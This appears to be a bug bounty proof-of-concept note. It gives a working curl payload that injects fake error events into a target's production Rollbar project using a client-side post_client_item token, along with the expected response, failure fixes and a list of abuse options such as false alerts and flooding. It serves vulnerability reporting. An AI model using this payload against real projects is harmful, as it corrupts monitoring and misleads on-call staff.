# Rollbar Token Injection PoC

When you find a Rollbar `post_client_item` token in client-side code, verify exploitability with this exact payload format.

## Key Discovery

`post_client_item` tokens do NOT work with header-based auth (`X-Rollbar-Access-Token`). They require the token in the JSON body as `access_token`, and the payload must include browser-specific fields (`platform: "browser"`, `framework: "browser-js"`).

## Verified Working PoC

```bash
curl -s -X POST "https://api.rollbar.com/api/1/item/" \
  -H "Content-Type: application/json" \
  -d '{
    "access_token": "<TOKEN>",
    "data": {
      "environment": "production",
      "level": "error",
      "platform": "browser",
      "framework": "browser-js",
      "language": "javascript",
      "body": {
        "trace": {
          "frames": [{
            "filename": "https://app.target.com/static/js/main.js",
            "lineno": 1, "colno": 1, "method": "test"
          }],
          "exception": {
            "class": "Error",
            "message": "Token verification for bug bounty report"
          }
        }
      },
      "request": {"url": "https://app.target.com/", "user_ip": "0.0.0.0"},
      "client": {"javascript": {"browser": "Chrome", "code_version": "test"}},
      "notifier": {"name": "rollbar-browser-js", "version": "2.0"}
    }
  }'
```

## Expected Success Response

```json
{"err": 0, "result": {"uuid": "2b7ee06d43ab46ab89dbc7ef8e83ea05"}}
```

`err: 0` confirms successful injection. The `uuid` is the event ID in their Rollbar project.

## Common Failure Modes

| Error | Cause | Fix |
|-------|-------|-----|
| `insufficient privileges: post_server_item scope is required` | Token sent in header or wrong endpoint | Use JSON body with `access_token` field |
| `insufficient privileges: read scope is required` | Token is `post_client_item` only (expected) | This confirms the token IS valid — it's a write-only client token |
| No response / timeout | Wrong endpoint | Use `/api/1/item/` not `/api/1/project/` |

## Severity Assessment

- **CWE-798** (Use of Hard-coded Credentials) — token is embedded in client-side JS
- **CVSS 7.5** (High) — unauthenticated remote attacker can inject arbitrary error events into production monitoring
- Even `post_client_item` scope is reportable — it allows:
  - Error injection into production dashboards
  - Triggering false on-call alerts
  - Flooding to mask real production issues
  - Social engineering via fake error messages